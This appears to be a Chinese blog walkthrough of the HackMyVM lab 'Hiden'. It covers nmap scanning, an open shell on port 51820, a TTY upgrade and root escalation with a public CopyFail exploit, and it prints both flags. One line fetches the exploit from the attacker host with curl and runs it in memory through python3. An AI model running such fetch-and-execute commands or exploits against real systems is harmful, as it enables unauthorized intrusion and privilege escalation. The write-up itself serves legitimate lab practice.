+++
date = '2026-12-17T19:10:15+08:00'
draft = false
title = '[HMV]Hiden渗透记录'
tags = ['渗透','HackMyVM','CopyFail']
categories = ["靶机渗透"]
+++

## 主机发现&端口扫描

攻击机IP：192.168.100.51  
靶机IP：192.168.100.230

```shell
┌──(kali㉿kali)-[~/Hiden]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 192.168.100.51
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.100.202 d0:65:78:4c:15:bc       (Unknown)
192.168.100.205 66:60:15:aa:44:28       (Unknown: locally administered)
192.168.100.230 08:00:27:6b:4a:02       PCS Systemtechnik GmbH

3 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.953 seconds (131.08 hosts/sec). 3 responded
```

探测开放端口, 发现一个奇怪的51820端口开放

```shell
┌──(kali㉿kali)-[~/Hiden]
└─$ nmap -Pn -sT --min-rate 10000 -p- 192.168.100.230
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 19:18 +0800
Nmap scan report for 192.168.100.230
Host is up (0.00013s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT      STATE SERVICE
22/tcp    open  ssh
51820/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 1.93 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/Hiden]
└─$ nmap -Pn -sT -sV -sC -O -p22,51820,1 192.168.100.230
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 19:19 +0800
Nmap scan report for 192.168.100.230
Host is up (0.00042s latency).

PORT      STATE  SERVICE    VERSION
1/tcp     closed tcpmux
22/tcp    open   ssh        OpenSSH 10.0p2 Debian 7+deb13u2 (protocol 2.0)
51820/tcp open   tcpwrapped
MAC Address: 08:00:27:6B:4A:02 (Oracle VirtualBox virtual NIC)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/17%OT=22%CT=1%CU=30752%PV=Y%DS=1%DC=D%G=Y%M=080027
OS:%TM=6B23C556%P=x86_64-pc-linux-gnu)SEQ(SP=102%GCD=1%ISR=10B%TI=Z%CI=Z%TS
OS:=A)SEQ(SP=106%GCD=1%ISR=10E%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=107%GCD=1%ISR=10B
OS:%TI=Z%CI=Z%TS=A)SEQ(SP=F9%GCD=1%ISR=107%TI=Z%CI=Z%TS=A)SEQ(SP=FE%GCD=1%I
OS:SR=10D%TI=Z%CI=Z%TS=A)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW7%
OS:O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4
OS:=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M5B4NNSNW7%CC=Y%Q=)T1(R
OS:=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=
OS:A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C
OS:2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=Y%
OS:T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%R
OS:IPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.50 seconds
```

漏洞扫描, 没有任何收获

```shell
┌──(kali㉿kali)-[~/Hiden]
└─$ nmap -Pn --script=vuln -p22,51820 192.168.100.230
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 19:20 +0800
Nmap scan report for 192.168.100.230
Host is up (0.00032s latency).

PORT      STATE SERVICE
22/tcp    open  ssh
51820/tcp open  unknown
MAC Address: 08:00:27:6B:4A:02 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 17.85 seconds
```

UDP扫描, 没有收获

```shell
┌──(kali㉿kali)-[~/Hiden]
└─$ nmap -sU --top-ports 20 192.168.100.230
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 19:21 +0800
Nmap scan report for 192.168.100.230
Host is up (0.00052s latency).

PORT      STATE         SERVICE
53/udp    closed        domain
67/udp    closed        dhcps
68/udp    open|filtered dhcpc
69/udp    closed        tftp
123/udp   closed        ntp
135/udp   closed        msrpc
137/udp   closed        netbios-ns
138/udp   closed        netbios-dgm
139/udp   closed        netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   closed        microsoft-ds
500/udp   closed        isakmp
514/udp   closed        syslog
520/udp   closed        route
631/udp   closed        ipp
1434/udp  closed        ms-sql-m
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
49152/udp closed        unknown
MAC Address: 08:00:27:6B:4A:02 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 17.81 seconds
```

## 51820端口探测

使用nc连接这个端口, 输入一些常见命令, 发现能响应ls, pwd, exit, 那么应该就是一个shell, 我们相当于直接拿到shell了......

```shell
┌──(kali㉿kali)-[~/Hiden]
└─$ nc 192.168.100.230 51820
get
ls
bin
boot
dev
etc
home
initrd.img
initrd.img.old
lib
lib64
lost+found
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
vmlinuz
vmlinuz.old
pdw
pwd
/
clear
exit
```

## 权限提升

靶机有python, 升级终端以获得更好的交互体验

```shell
which python3
/usr/bin/python3
python3 -c "import pty;pty.spawn('/bin/bash')"
hidden@cache:/$
```

在home中发现hiden用户的家目录, 里面有user.txt, 获得User Flag

```shell
hidden@cache:/$ cd /home
cd /home
hidden@cache:/home$ ls
ls
hidden
hidden@cache:/home$ cd hidden
cd hidden
hidden@cache:~$ ls -a
ls -a
.  ..  .bash_history  .bash_logout  .bashrc  .local  .profile  user.txt
hidden@cache:~$ cat user.txt
cat user.txt
c55b38382f0e0bc741c26b1eb76e821f10352fe44b80ed99f8285f9bb174602d
```

下载[copy-fail-CVE-2026-31431](https://github.com/theori-io/copy-fail-CVE-2026-31431) exp, 传输到靶机并通过curl+输入重定向符使其在内存中执行

注意: `CopyFail`exp的末尾使用了os.system("su"), 这需要交互界面, 如果直接用管道符传会因为stdin被占用而失败

```shell
hidden@cache:~$ python3 <(curl -fsS http://192.168.100.51:8000/copy_fail_exp.py)
# whoami
root
```

读取root flag

```shell
# cd /root;ls -a
.  ..  .bash_history  .bashrc  .lesshst  .local  .profile  .ssh  root.txt
# cat root.txt
0b6e3aa6c5aac00bde14d9bde02e889fcec4dddd98d8c00d79cd0c2c02b65155
```

很简单的靶机, 但提权过程中需要利用现代漏洞
